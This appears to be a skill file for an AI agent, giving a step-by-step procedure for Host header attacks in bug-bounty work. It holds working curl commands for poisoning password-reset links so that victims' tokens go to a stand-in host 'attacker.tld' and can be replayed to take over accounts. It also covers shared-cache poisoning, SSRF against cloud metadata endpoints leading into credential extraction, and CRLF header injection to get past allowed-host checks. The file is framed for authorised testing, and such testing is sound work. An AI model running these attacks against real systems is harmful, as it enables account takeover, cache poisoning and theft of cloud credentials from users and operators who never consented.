---
name: host-header-attacks
description: Host header attacks: routing, reset poisoning, cache confusion
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, web]
metadata:
  hermes:
    tags: [host-header, web-exploitation, cache-poisoning, ssrf, password-reset, routing-bypass]
    related_skills: [auth-bypass, web-exploitation, bug-bounty-reporting]
---

# Host Header Attacks

Many applications trust the `Host` header for link generation, routing, and cache keys even though it is fully attacker-controlled. Proxies add more spoofable headers (`X-Forwarded-Host`, `X-Original-Host`, `X-Host`) that frameworks often trust first. Attack surfaces: poisoned password-reset links, routing/alias bypass, web cache poisoning, and SSRF when the server resolves Host to a backend.

## When to Use

- App builds absolute URLs from Host (reset links, passwordless login, redirects, OAuth callback base, sitemap/OG URLs, email links).
- Virtual hosting / vhost aliases / rewrite rules that select backends or routes by Host.
- Caches or CDNs where Host or Host-derived headers may be part of (or omitted from) the cache key.
- Internal services that proxy to a backend chosen via Host header.

## Procedure

1. **Map Host handling.** Request the same path with different Host values and diff responses.
   *Check:* `curl -s -H "Host: evil.example" https://target/page | diff - <(curl -s https://target/page)` — any differing links, redirects, or behavior is a lead.

2. **Test forwarded-header trust.** Try `X-Forwarded-Host`, `X-Original-Host`, `X-Host`, `X-Forwarded-Server`, and `Forwarded: host=evil.example`.
   *Check:* Reflected in links/redirects even when plain `Host` is overridden by the proxy — frameworks (Django `USE_X_FORWARDED_HOST`, Rails `ForwardedHost`, Laravel `TRUSTED_PROXIES`) often prefer these.

3. **Poison password reset.** Trigger a reset with the attacker-controlled header:
   `curl -s -X POST -H "X-Forwarded-Host: attacker.tld" -d "email=victim@target.com" https://target/reset`.
   The email's absolute link is often built as `https://<Host>/reset?token=...`. Inspect BOTH email parts: some apps put a safe base URL in the body but the token-bearing anchor (or a "click here" fallback plain-text URL) from Host — one of the two usually leaks. Have the attacker.tld server log `GET /reset?token=...` requests to capture the victim's token.
   *Check:* Attacker logs receive the token; replay `https://target/reset?token=<captured>` to set the victim's password.

4. **Routing/alias bypass.** Probe default vhost behavior: `Host: localhost`, `Host: 127.0.0.1`, empty Host, internal hostnames (`internal`, `admin.local`, k8s service names), and rewrite rules keyed on Host (`RewriteCond %{HTTP:Host}`). Admin panels or debug routes sometimes bind only to an internal vhost name.
   *Check:* `curl -s -H "Host: admin.internal" https://target/` returns the internal app instead of the public one.

5. **Cache poisoning via Host.** If a response varies with Host and is cached, poison the shared cache: send `X-Forwarded-Host: attacker.tld` on a request for a popular URL, then request it without the header from another client.
   *Check:* A second plain `curl https://target/popular-page` (no special headers) now shows the attacker-controlled URL — cache key omitted Host/forwarded-host while the app used it.

6. **SSRF via Host.** If the server resolves or forwards based on Host (proxies, virtual-host routing to backends), point it at internal targets: `Host: 169.254.169.254`, `Host: metadata.google.internal`, or an internal service name with a probing path.
   *Check:* Response content, timing, or error pages leak internal service fingerprints (e.g. cloud metadata XML/JSON).

Also note: **duplicate Host headers** (`Host: good.com` + `Host: evil.com` on one request) behave differently per stack — proxies forward the first, frameworks may read the last; test both orders.

## Pitfalls

- Some frameworks reject unknown Hosts (Django `ALLOWED_HOSTS`, Rails `host_authorization`) — use forwarded headers or header injection (`Host: target.com\r\nX-Forwarded-Host: evil`) to get past.
- A poisoning PoC may hit a cache in your egress path (VPN/corp proxy), not the target's cache — verify from a clean second client.
- Reset-link tests send real emails; use an address you control or a dedicated test user to avoid locking out real users.
- Absolute-URL construction may sanitize Host but not the forwarded header (or vice versa) — test each header in isolation before combining.
- Don't claim impact from reflected Host only in your own request; impact requires the value reaching another user (email, cache) or an internal resource.

## Verification (MANDATORY)

1. **Fresh reproduce:** rerun the winning request immediately in a clean shell; keep the raw command + full response output as the primary artifact.
2. **Negative control:** rerun the identical request WITHOUT the malicious header — it must not produce the poisoned/internal/cached result, proving the header is the cause.
3. **Artifact check (60s):** within 60 seconds confirm the real-world effect: attacker log receives the token, second clean client gets poisoned cache content, or internal response returns.
4. **Verdict:** mark the finding `CONFIRMED` only if 1-3 all pass; otherwise `REJECTED` and delete the rejected PoC artifacts from the report. Never report unverified Host reflection as an attack.

## Handoff

- Confirmed reset-token capture or vhost admin access → `auth-bypass` for session/privilege escalation paths.
- Host-based SSRF hitting metadata or internal services → `ssrf-cloud-deepdive` for credential extraction.
- Report writing, severity framing, and bounty submission → `bug-bounty-reporting`.
